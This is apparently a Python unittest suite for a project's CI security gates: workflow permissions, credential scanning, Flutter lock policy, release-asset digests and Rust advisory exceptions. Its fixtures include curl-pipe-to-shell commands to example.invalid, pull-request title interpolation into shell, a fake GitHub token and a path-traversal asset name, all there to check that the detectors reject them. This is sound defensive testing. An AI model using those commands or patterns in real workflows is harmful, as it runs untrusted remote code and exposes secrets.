from __future__ import annotations

import hashlib
import json
import subprocess
import sys
import tempfile
import textwrap
import unittest
from pathlib import Path

SECURITY_DIR = Path(__file__).resolve().parents[1]
if str(SECURITY_DIR) not in sys.path:
    sys.path.insert(0, str(SECURITY_DIR))

import aggregate_evidence
import credential_scan
import dependency_reports
import flutter_lock_policy
import flutter_outdated_triage
import verify_release_assets
import workflow_check_contract
import workflow_permissions


HEAD_SHA = "a" * 40
WORKFLOW_SHA = "b" * 40
NEEDS_SUCCESS = {
    "repository-policy": "success",
    "rust-dependencies": "success",
    "go-dependencies": "success",
    "flutter-dependencies": "success",
    "release-assets": "success",
}


class WorkflowPermissionTests(unittest.TestCase):
    def write_workflow(self, root: Path, name: str, content: str) -> Path:
        path = root / ".github" / "workflows" / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(content, encoding="utf-8")
        return path

    def test_read_only_workflow_passes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on:
  pull_request:
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262
""",
            )
            self.assertEqual(workflow_permissions.run(root)["result"], "pass")

    def test_non_release_write_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on:
  push:
permissions:
  contents: write
jobs: {}
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(
                any(item["code"] == "write_permission_not_allowlisted" for item in evidence["findings"])
            )

    def test_release_write_passes_with_tag_trigger(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "release.yml",
                """name: Release
on:
  push:
    tags: ["v*"]
  workflow_dispatch:
permissions:
  contents: write
jobs:
  publish:
    runs-on: ubuntu-latest
    steps: []
""",
            )
            self.assertEqual(workflow_permissions.run(root)["result"], "pass")

    def test_server_image_can_publish_packages_with_a_scoped_exception(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(root, "build-server.yml", """name: Server
on:
  push:
    tags: ["server-v*"]
permissions:
  contents: read
jobs:
  image:
    if: startsWith(github.ref, 'refs/tags/server-v')
    permissions:
      contents: read
      packages: write
    runs-on: ubuntu-latest
    steps: []
""")
            evidence = workflow_permissions.run(root)
            self.assertEqual(evidence["result"], "pass", evidence["findings"])
            exceptions = [item for item in evidence["allowlisted_exceptions"]
                          if item["permission"] == "packages"]
            self.assertEqual(len(exceptions), 1)
            self.assertEqual(exceptions[0]["path"], ".github/workflows/build-server.yml")
            self.assertEqual(exceptions[0]["scope"], "job:image")
            self.assertTrue(exceptions[0]["reason"])

    def test_server_package_exception_cannot_expand_its_write_scope(self) -> None:
        cases = (
            ("build-server.yml", "image", "packages", True),
            ("build-server.yml", "build", "packages", False),
            ("ci.yml", "image", "packages", False),
            ("build-server.yml", "image", "id-token", False),
        )
        for filename, job, permission, workflow_level in cases:
            with self.subTest(filename=filename, job=job, permission=permission,
                              workflow_level=workflow_level), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                top = f"  {permission}: write\n" if workflow_level else "  contents: read\n"
                scoped = "" if workflow_level else f"    permissions:\n      {permission}: write\n"
                self.write_workflow(root, filename, (
                    "name: Server\non:\n  push:\n    tags: [\"server-v*\"]\npermissions:\n" + top
                    + "jobs:\n  " + job + ":\n" + scoped
                    + "    runs-on: ubuntu-latest\n    steps: []\n"
                ))
                evidence = workflow_permissions.run(root)
                self.assertEqual(evidence["result"], "fail")
                expected_scope = "workflow" if workflow_level else "job:" + job
                self.assertTrue(any(
                    item["code"] == "write_permission_not_allowlisted" and item["scope"] == expected_scope
                    for item in evidence["findings"]
                ), evidence["findings"])

    def test_server_image_package_write_is_still_forbidden_on_pull_requests(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(root, "build-server.yml", """name: Server
on:
  pull_request:
permissions:
  contents: read
jobs:
  image:
    permissions:
      packages: write
    runs-on: ubuntu-latest
    steps: []
""")
            evidence = workflow_permissions.run(root)
            self.assertEqual(evidence["result"], "fail")
            self.assertTrue(any(item["code"] == "write_permission_on_pr_event"
                                and item["scope"] == "job:image" for item in evidence["findings"]))

    def distribution_workflow(self) -> str:
        # Exercise the actual workflow, not a simplified copy of its security guard.
        return (SECURITY_DIR.parents[1] / ".github/workflows/distribution-mirror.yml").read_text()

    def test_distribution_write_exception_requires_the_real_publish_boundary(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(root, "distribution-mirror.yml", self.distribution_workflow())
            evidence = workflow_permissions.run(root)
            self.assertEqual(evidence["result"], "pass", evidence["findings"])
            exceptions = [entry for entry in evidence["allowlisted_exceptions"]
                          if entry["path"] == ".github/workflows/distribution-mirror.yml"]
            self.assertEqual(len(exceptions), 1)
            self.assertEqual(exceptions[0]["scope"], "job:publish")
            self.assertEqual(exceptions[0]["permission"], "contents")
            self.assertNotIn("distribution-mirror.yml", evidence["write_allowlist"])

    def test_distribution_write_exception_cannot_expand_to_other_scopes(self) -> None:
        source = self.distribution_workflow()
        cases = {
            "workflow": ("distribution-mirror.yml", source.replace("  contents: read", "  contents: write", 1), "workflow"),
            "other_job": ("distribution-mirror.yml", source + "\n  rogue:\n    permissions:\n      contents: write\n    runs-on: ubuntu-latest\n    steps: []\n", "job:rogue"),
            "other_workflow": ("distribution-mirror.yaml", source, "job:publish"),
            "other_permission": ("distribution-mirror.yml", source.replace("      contents: write", "      packages: write", 1), "job:publish"),
        }
        for label, (filename, text, scope) in cases.items():
            with self.subTest(label=label), tempfile.TemporaryDirectory() as tmp:
                root = Path(tmp)
                self.write_workflow(root, filename, text)
                evidence = workflow_permissions.run(root)
                self.assertEqual(evidence["result"], "fail")
                self.assertTrue(any(
                    finding["code"] == "write_permission_not_allowlisted"
                    and finding["scope"] == scope for finding in evidence["findings"]
                ), evidence["findings"])

    def test_distribution_write_exception_fails_if_protected_boundary_changes(self) -> None:
        source = self.distribution_workflow()
        before, publish = source.split("\n  publish:\n", 1)
        prefix = before + "\n  publish:\n"
        cases = {
            "additional_push_trigger": source.replace("on:\n", "on:\n  push:\n", 1),
            "added_pr_trigger": source.replace("on:\n", "on:\n  pull_request:\n", 1),
            "added_pr_target": source.replace("on:\n", "on:\n  pull_request_target:\n", 1),
            "manual_default_true": source.replace("default: false", "default: true", 1),
            "different_main_ref": prefix + publish.replace("refs/heads/main", "refs/heads/dev", 1),
            "public_repo_guard_removed": prefix + publish.replace(" && github.event.repository.private == false", "", 1),
            "unconditional_publish": prefix + publish.replace("always() && !cancelled()", "always() || true", 1),
            "manual_opt_in_removed": prefix + publish.replace(" && inputs.publish", "", 1),
            "prepare_success_removed": prefix + publish.replace(" && needs.prepare.result == 'success'", "", 1),
            "schedule_opt_in_removed": prefix + publish.replace(" && vars.P2WLAN_DISTRIBUTION_REFRESH_ENABLED == 'true'", "", 1),
            "wrong_environment": prefix + publish.replace("'distribution-index-refresh'", "'unprotected'", 1),
            "environment_removed": prefix + publish.replace("    environment:", "    ignored-environment:", 1),
            "dependency_removed": prefix + publish.replace("    needs: prepare", "    needs: []", 1),
            "checkout_credentials_persisted": prefix + publish.replace("persist-credentials: false", "persist-credentials: true", 1),
            "checkout_credentials_default": prefix + publish.replace("          persist-credentials: false\n", "", 1),
            "checkout_untrusted_ref": prefix + publish.replace("          persist-credentials: false", "          persist-credentials: false\n          ref: other-branch", 1),
            "second_checkout": prefix + publish.replace("          persist-credentials: false", "          persist-credentials: false\n      - uses: Actions/Checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          persist-credentials: false", 1),
            "duplicate_condition": prefix + "    if: always()\n" + publish,
        }
        for label, text in cases.items():
            with self.subTest(label=label), tempfile.TemporaryDirectory() as tmp:
                self.assertNotEqual(source, text)
                root = Path(tmp)
                self.write_workflow(root, "distribution-mirror.yml", text)
                evidence = workflow_permissions.run(root)
                self.assertEqual(evidence["result"], "fail")
                self.assertTrue(any(item["code"] == "distribution_write_boundary_invalid"
                                    and item["scope"] == "job:publish"
                                    for item in evidence["findings"]), evidence["findings"])

    def test_pull_request_target_is_rejected(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on:
  pull_request_target:
permissions:
  contents: read
jobs: {}
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(
                any(item["code"] == "pull_request_target_forbidden" for item in evidence["findings"])
            )

    def test_production_signing_secret_is_release_only(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on:
  push:
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: echo safe
        env:
          ANDROID_KEY_ALIAS: ${{ secrets.ANDROID_KEY_ALIAS }}
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(
                any(item["code"] == "production_secret_outside_release_workflow" for item in evidence["findings"])
            )

    def test_floating_action_reference_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on: push
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(any(item["code"] == "floating_action_reference" for item in evidence["findings"]))

    def test_untrusted_shell_interpolation_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on: pull_request
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: |
          printf '%s' "${{ github.event.pull_request.title }}"
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(any(item["code"] == "untrusted_shell_interpolation" for item in evidence["findings"]))

    def test_remote_shell_pipe_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self.write_workflow(
                root,
                "ci.yml",
                """name: CI
on: push
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - run: curl -fsSL https://example.invalid/install.sh | sh
""",
            )
            evidence = workflow_permissions.run(root)
            self.assertTrue(any(item["code"] == "remote_shell_pipe" for item in evidence["findings"]))


class ProductionCredentialGateTests(unittest.TestCase):
    def run_gate(self, files: dict[str, str]) -> subprocess.CompletedProcess:
        marker = "      - name: Scan production credential transport\n        run: |\n"
        workflow = None
        for path in sorted((SECURITY_DIR.parents[1] / ".github/workflows").glob("*.yml")):
            candidate = path.read_text()
            if marker in candidate:
                workflow = candidate
                break
        self.assertIsNotNone(workflow, "credential transport gate step must exist in a workflow")
        command = textwrap.dedent(workflow.split(marker, 1)[1].split("\n\n", 1)[0])
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for name, contents in files.items():
                path = root / name
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(contents, encoding="utf-8")
            subprocess.run(["git", "init", "-q"], cwd=root, check=True, capture_output=True)
            subprocess.run(["git", "add", "."], cwd=root, check=True, capture_output=True)
            return subprocess.run(["bash", "-c", command], cwd=root, capture_output=True, text=True)

    def test_detector_and_negative_fixture_are_not_runtime_calls(self) -> None:
        result = self.run_gate({
            "scripts/security/credential_scan.py": 'pattern = "sessionStorage"\n',
            "scripts/security/tests/test_security_audit.py": 'fixture = "localStorage"\n',
        })
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)

    def test_production_and_neighboring_scripts_still_reject_credential_transport(self) -> None:
        cases = {
            "apps/flutter_client/lib/transport.dart": 'sessionStorage.setItem("token", token);',
            "client/daemon/src/transport.rs": 'localStorage.setItem("token", token);',
            "scripts/security/runtime.py": 'daemon --token secret',
            "scripts/security/tests/neighbor.py": 'p2wlan-daemon.token',
        }
        for path, contents in cases.items():
            with self.subTest(path=path):
                result = self.run_gate({path: contents})
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(path, result.stdout)
                self.assertIn("unsafe production credential transport", result.stderr)


class CredentialScanTests(unittest.TestCase):
    def test_fixed_asset_recovery_timestamp_storage_is_allowed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            path = root / "server/admin/legacy_chunks.go"
            path.parent.mkdir(parents=True)
            path.write_text(
                '  const previous=Number(sessionStorage.getItem("p2wlan-admin-asset-recovery")||0);\n'
                '    sessionStorage.setItem("p2wlan-admin-asset-recovery",String(Date.now()));\n',
                encoding="utf-8",
            )
            self.assertEqual(credential_scan.run(root)["result"], "pass")

    def test_browser_storage_timestamp_exception_rejects_other_values_and_calls(self) -> None:
        statements = (
            'sessionStorage.setItem("p2wlan-admin-asset-recovery", token);',
            'sessionStorage.setItem("p2wlan-admin-asset-recovery", String(now));',
            'sessionStorage.setItem("p2wlan-admin-asset-recovery", String(Date.now()) + token);',
            'sessionStorage.setItem("another-key", String(Date.now()));',
            'sessionStorage.setItem(key, String(Date.now()));',
            'localStorage.setItem("p2wlan-admin-asset-recovery", String(Date.now()));',
            'const previous=Number(sessionStorage.getItem("another-key")||0);',
            'const previous=sessionStorage.getItem("p2wlan-admin-asset-recovery");',
            'const previous=Number(sessionStorage.getItem("p2wlan-admin-asset-recovery")||token);',
            'sessionStorage.setItem("p2wlan-admin-asset-recovery",String(Date.now())); sessionStorage.setItem("token", token);',
            'sessionStorage.setItem(\n"p2wlan-admin-asset-recovery", token);',
        )
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            path = root / "server/admin/legacy_chunks.go"
            path.parent.mkdir(parents=True)
            for statement in statements:
                with self.subTest(statement=statement):
                    path.write_text(statement, encoding="utf-8")
                    evidence = credential_scan.run(root)
                    self.assertEqual(evidence["result"], "fail")
                    self.assertTrue(any(
                        item["code"] == "browser_secret_storage"
                        for item in evidence["findings"]
                    ))

    def test_high_confidence_token_and_xtrace_fail(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            token = "ghp_" + "abcdefghijklmnopqrstuvwxyz012345"
            (root / "script.sh").write_text(f"set -x\nTOKEN={token}\n", encoding="utf-8")
            evidence = credential_scan.run(root)
            codes = {item["code"] for item in evidence["findings"]}
            self.assertIn("shell_xtrace", codes)
            self.assertIn("github_token", codes)

    def test_actions_secret_env_mapping_and_stdin_are_allowed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "safe.yml").write_text(
                """env:
  TOKEN: ${{ secrets.API_TOKEN }}
run: printf '%s\\n' "$TOKEN" | ./daemon --token-file /dev/stdin
""",
                encoding="utf-8",
            )
            self.assertEqual(credential_scan.run(root)["result"], "pass")

    def test_direct_actions_secret_interpolation_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "unsafe.yml").write_text("run: echo '${{ secrets.API_TOKEN }}'\n", encoding="utf-8")
            evidence = credential_scan.run(root)
            self.assertTrue(any(item["code"] == "direct_actions_secret_interpolation" for item in evidence["findings"]))

    def test_placeholder_private_key_is_not_real(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "test.dart").write_text(
                "-----BEGIN PRIVATE KEY-----\nMIIEv...\n-----END PRIVATE KEY-----\n",
                encoding="utf-8",
            )
            self.assertEqual(credential_scan.run(root)["result"], "pass")

    def test_binary_plaintext_token_fails_when_enabled(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            token = "ghp_" + "abcdefghijklmnopqrstuvwxyz012345"
            (root / "artifact.bin").write_bytes(token.encode())
            evidence = credential_scan.run(root, scan_binary=True)
            self.assertTrue(any(item["code"] == "binary_github_token" for item in evidence["findings"]))

    def test_sensitive_key_filename_fails_even_when_binary(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "id_rsa").write_bytes(b"not-a-real-key")
            evidence = credential_scan.run(root)
            self.assertTrue(any(item["code"] == "tracked_sensitive_file" for item in evidence["findings"]))

    def test_empty_scan_scope_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            evidence = credential_scan.run(Path(tmp))
            self.assertTrue(any(item["code"] == "empty_scan_scope" for item in evidence["findings"]))
            self.assertEqual(evidence["result"], "fail")

    def test_empty_workflow_scope_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            evidence = workflow_permissions.run(Path(tmp))
            self.assertTrue(any(item["code"] == "workflow_scope_empty" for item in evidence["findings"]))
            self.assertEqual(evidence["result"], "fail")

    def test_remote_shell_pipe_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "install.sh").write_text("curl https://example.invalid/x | sh\n", encoding="utf-8")
            evidence = credential_scan.run(root)
            self.assertTrue(any(item["code"] == "remote_shell_pipe" for item in evidence["findings"]))


class FlutterPolicyTests(unittest.TestCase):
    def test_hosted_and_sdk_sources_pass(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            lock = Path(tmp) / "pubspec.lock"
            lock.write_text(
                """packages:
  crypto:
    dependency: direct main
    description:
      name: crypto
      sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
      url: "https://pub.dev"
    source: hosted
    version: "3.0.7"
  flutter:
    dependency: direct main
    description: flutter
    source: sdk
    version: "0.0.0"
""",
                encoding="utf-8",
            )
            self.assertEqual(flutter_lock_policy.run(lock)["result"], "pass")

    def test_git_source_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            lock = Path(tmp) / "pubspec.lock"
            lock.write_text(
                """packages:
  unsafe_dep:
    dependency: direct main
    description: {}
    source: git
    version: "1.0.0"
""",
                encoding="utf-8",
            )
            self.assertEqual(flutter_lock_policy.run(lock)["result"], "fail")

    def test_manifest_override_and_path_source_fail(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            lock = root / "pubspec.lock"
            lock.write_text(
                """packages:
  safe:
    description:
      sha256: aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
      url: https://pub.dev
    source: hosted
    version: 1.0.0
""",
                encoding="utf-8",
            )
            manifest = root / "pubspec.yaml"
            manifest.write_text(
                """dependencies:
  local:
    path: ../local
dependency_overrides:
  safe: 1.0.1
""",
                encoding="utf-8",
            )
            evidence = flutter_lock_policy.run(lock, manifest=manifest)
            codes = {item["code"] for item in evidence["findings"]}
            self.assertIn("dependency_override", codes)
            self.assertIn("untrusted_manifest_source", codes)

    def write_outdated(self, root: Path, packages: list[dict]) -> Path:
        path = root / "outdated.json"
        path.write_text(json.dumps({"packages": packages}), encoding="utf-8")
        return path

    def test_transitive_drift_is_classified_not_hidden(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(
                Path(tmp),
                [
                    {
                        "package": "material_color_utilities",
                        "kind": "transitive",
                        "current": {"version": "0.13.0"},
                        "resolvable": {"version": "0.13.0"},
                        "latest": {"version": "0.13.1"},
                    }
                ],
            )
            evidence = flutter_outdated_triage.run(report)
            self.assertEqual(evidence["result"], "pass")
            self.assertEqual(evidence["packages"][0]["classification"], "transitive_or_sdk_pinned")

    def test_direct_resolvable_update_blocks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(
                Path(tmp),
                [
                    {
                        "package": "direct_dep",
                        "kind": "direct",
                        "current": {"version": "1.0.0"},
                        "resolvable": {"version": "1.1.0"},
                        "latest": {"version": "1.1.0"},
                    }
                ],
            )
            self.assertEqual(flutter_outdated_triage.run(report)["result"], "fail")

    def test_direct_constraint_pinned_does_not_block(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(
                Path(tmp),
                [
                    {
                        "package": "direct_dep",
                        "kind": "direct",
                        "current": {"version": "0.5.3"},
                        "upgradable": {"version": "0.5.3"},
                        "resolvable": {"version": "0.7.0"},
                        "latest": {"version": "0.7.0"},
                    }
                ],
            )
            evidence = flutter_outdated_triage.run(report)
            self.assertEqual(evidence["result"], "pass")
            self.assertEqual(
                evidence["packages"][0]["classification"],
                "direct_constraint_or_sdk_pinned",
            )

    def test_discontinued_package_blocks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(
                Path(tmp),
                [
                    {
                        "package": "old_dep",
                        "kind": "transitive",
                        "current": {"version": "1.0.0"},
                        "latest": {"version": "1.0.0"},
                        "isDiscontinued": True,
                    }
                ],
            )
            self.assertEqual(flutter_outdated_triage.run(report)["result"], "fail")

    def test_advisory_affected_package_blocks(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(
                Path(tmp),
                [
                    {
                        "package": "affected_dep",
                        "kind": "transitive",
                        "current": {"version": "1.0.0"},
                        "latest": {"version": "1.0.0"},
                        "isCurrentAffectedByAdvisory": True,
                    }
                ],
            )
            evidence = flutter_outdated_triage.run(report)
            self.assertEqual(evidence["result"], "fail")
            self.assertEqual(
                evidence["packages"][0]["classification"],
                "current_version_affected_by_advisory",
            )

    def test_malformed_outdated_package_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            report = self.write_outdated(Path(tmp), [None])
            evidence = flutter_outdated_triage.run(report)
            self.assertEqual(evidence["result"], "fail")
            self.assertTrue(any(item["code"] == "invalid_package_record" for item in evidence["findings"]))


class ReleaseAssetTests(unittest.TestCase):
    def make_release(self, root: Path) -> tuple[Path, Path]:
        assets_dir = root / "assets"
        assets_dir.mkdir()
        names = [
            "p2wlan-android-arm64-release.apk",
            "p2wlan-ios-arm64-unsigned.ipa",
            "p2wlan-linux-x64.tar.gz",
            "p2wlan-macos-arm64.dmg",
            "p2wlan-macos-x64.dmg",
            "p2wlan-windows-x64-setup.exe",
            "p2wlan-linux-arm64-cli.tar.gz",
            "p2wlan-linux-x64-cli.tar.gz",
        ]
        assets = []
        for index, name in enumerate(names):
            content = f"asset-{index}".encode()
            path = assets_dir / name
            path.write_bytes(content)
            assets.append(
                {
                    "name": name,
                    "state": "uploaded",
                    "size": len(content),
                    "digest": f"sha256:{hashlib.sha256(content).hexdigest()}",
                }
            )
        release = root / "release.json"
        release.write_text(
            json.dumps(
                {
                    "id": 1,
                    "tag_name": "v0.1.147",
                    "draft": False,
                    "prerelease": False,
                    "assets": assets,
                }
            ),
            encoding="utf-8",
        )
        return release, assets_dir

    def test_matching_release_assets_pass(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            release, assets = self.make_release(Path(tmp))
            self.assertEqual(verify_release_assets.run(release, assets)["result"], "pass")

    def test_digest_mismatch_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            release, assets = self.make_release(Path(tmp))
            (assets / "p2wlan-linux-x64-cli.tar.gz").write_bytes(b"tampered")
            evidence = verify_release_assets.run(release, assets)
            self.assertTrue(any(item["code"] == "asset_digest_mismatch" for item in evidence["findings"]))

    def test_checksum_sidecar_is_verified(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            release, assets = self.make_release(root)
            name = "p2wlan-linux-x64-cli.tar.gz"
            product = assets / name
            sidecar_name = f"{name}.sha256"
            sidecar_content = f"{hashlib.sha256(product.read_bytes()).hexdigest()}  {name}\n".encode()
            (assets / sidecar_name).write_bytes(sidecar_content)
            payload = json.loads(release.read_text(encoding="utf-8"))
            payload["assets"].append(
                {
                    "name": sidecar_name,
                    "state": "uploaded",
                    "size": len(sidecar_content),
                    "digest": f"sha256:{hashlib.sha256(sidecar_content).hexdigest()}",
                }
            )
            release.write_text(json.dumps(payload), encoding="utf-8")
            self.assertEqual(verify_release_assets.run(release, assets)["result"], "pass")

    def test_checksum_sidecar_mismatch_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            release, assets = self.make_release(root)
            name = "p2wlan-linux-x64-cli.tar.gz"
            product = assets / name
            (assets / f"{name}.sha256").write_text(f"{'0' * 64}  {name}\n", encoding="utf-8")
            payload = json.loads(release.read_text(encoding="utf-8"))
            payload["assets"].append(
                {
                    "name": f"{name}.sha256",
                    "state": "uploaded",
                    "size": (assets / f"{name}.sha256").stat().st_size,
                    "digest": f"sha256:{hashlib.sha256((assets / f'{name}.sha256').read_bytes()).hexdigest()}",
                }
            )
            release.write_text(json.dumps(payload), encoding="utf-8")
            evidence = verify_release_assets.run(release, assets)
            self.assertTrue(any(item["code"] == "checksum_sidecar_mismatch" for item in evidence["findings"]))

    def test_asset_path_traversal_fails_without_reading_outside_root(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            release, assets = self.make_release(root)
            payload = json.loads(release.read_text(encoding="utf-8"))
            payload["assets"][0]["name"] = "../outside"
            release.write_text(json.dumps(payload), encoding="utf-8")
            evidence = verify_release_assets.run(release, assets)
            self.assertTrue(any(item["code"] == "unsafe_asset_name" for item in evidence["findings"]))


class DependencyReportTests(unittest.TestCase):
    def advisory_exception(self, advisory_id: str = "RUSTSEC-2024-0429") -> dict[str, object]:
        return {
            "advisory_id": advisory_id,
            "package": "glib",
            "affected_version": "0.18.5",
            "dependency_path": "p2wlan-tray -> tao -> tray-icon -> libappindicator -> glib",
            "status": "temporary_exception",
            "rationale": "GTK3 tray backend cannot consume the fixed glib release yet.",
            "mitigation": "Keep the tray opt-in and revisit the backend before the review date.",
            "tracking_issue": 52,
            "review_by": "2099-09-30",
        }

    def rust_args(
        self,
        root: Path,
        *,
        deny_config: Path | None = None,
        advisory_exceptions: Path | None = None,
    ) -> object:
        audit = root / "audit.json"
        audit.write_text('{"vulnerabilities":{"count":0},"warnings":{}}', encoding="utf-8")
        fuzz_audit = root / "fuzz-audit.json"
        fuzz_audit.write_text(audit.read_text(encoding="utf-8"), encoding="utf-8")
        deny = root / "deny.jsonl"
        completed = {
            "type": "summary",
            "fields": {
                check: {"errors": 0, "warnings": 0, "notes": 0, "helps": 0}
                for check in ["advisories", "bans", "licenses", "sources"]
            },
        }
        deny.write_text(json.dumps(completed) + "\n", encoding="utf-8")
        fuzz_deny = root / "fuzz-deny.jsonl"
        fuzz_deny.write_text(deny.read_text(encoding="utf-8"), encoding="utf-8")
        return type(
            "Args",
            (),
            {
                "root_audit": audit,
                "fuzz_audit": fuzz_audit,
                "root_deny": deny,
                "fuzz_deny": fuzz_deny,
                "deny_config": deny_config or root / "deny.toml",
                "advisory_exceptions": advisory_exceptions or root / "advisory-exceptions.json",
                "root_audit_status": 0,
                "fuzz_audit_status": 0,
                "root_deny_status": 0,
                "fuzz_deny_status": 0,
                "head_sha": HEAD_SHA,
                "cargo_audit_version": "cargo-audit 0.22.2",
                "cargo_deny_version": "cargo-deny 0.20.2",
            },
        )()

    def write_rust_contract(
        self,
        root: Path,
        *,
        ignored: list[str] | None = None,
        exceptions: list[dict[str, object]] | None = None,
    ) -> tuple[Path, Path]:
        deny = root / "deny.toml"
        deny.write_text(
            "[advisories]\nignore = " + json.dumps(ignored or ["RUSTSEC-2024-0429"]) + "\n",
            encoding="utf-8",
        )
        metadata = root / "advisory-exceptions.json"
        metadata.write_text(
            json.dumps({"exceptions": exceptions or [self.advisory_exception()]}),
            encoding="utf-8",
        )
        return deny, metadata

    def test_rust_report_reads_repository_zero_exception_contract(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            args = self.rust_args(
                root,
                deny_config=SECURITY_DIR.parents[1] / "deny.toml",
                advisory_exceptions=SECURITY_DIR.parents[1] / "security" / "advisory-exceptions.json",
            )
            evidence = dependency_reports.rust_summary(args)
            self.assertEqual(evidence["result"], "pass")
            self.assertEqual(evidence["advisory_exception_count"], 0)
            self.assertEqual(evidence["advisory_exception_ids"], [])
            self.assertEqual(evidence["advisory_ignores"], [])

    def test_rust_deny_ignore_without_metadata_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            deny, metadata = self.write_rust_contract(root)
            metadata.unlink()
            evidence = dependency_reports.rust_summary(
                self.rust_args(root, deny_config=deny, advisory_exceptions=metadata)
            )
            self.assertEqual(evidence["result"], "fail")
            self.assertIn(
                "advisory_exception_metadata_invalid",
                {item["code"] for item in evidence["findings"]},
            )

    def test_rust_metadata_extra_id_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            deny, metadata = self.write_rust_contract(
                root,
                exceptions=[self.advisory_exception(), self.advisory_exception("RUSTSEC-EXTRA")],
            )
            evidence = dependency_reports.rust_summary(
                self.rust_args(root, deny_config=deny, advisory_exceptions=metadata)
            )
            self.assertEqual(evidence["result"], "fail")
            self.assertIn(
                "advisory_exception_metadata_extra_id",
                {item["code"] for item in evidence["findings"]},
            )

    def test_rust_metadata_duplicate_id_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            deny, metadata = self.write_rust_contract(
                root,
                exceptions=[self.advisory_exception(), self.advisory_exception()],
            )
            evidence = dependency_reports.rust_summary(
                self.rust_args(root, deny_config=deny, advisory_exceptions=metadata)
            )
            self.assertEqual(evidence["result"], "fail")
            self.assertIn(
                "advisory_exception_metadata_duplicate_id",
                {item["code"] for item in evidence["findings"]},
            )

    def test_rust_expired_review_date_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            expired = self.advisory_exception()
            expired["review_by"] = "2000-01-01"
            deny, metadata = self.write_rust_contract(root, exceptions=[expired])
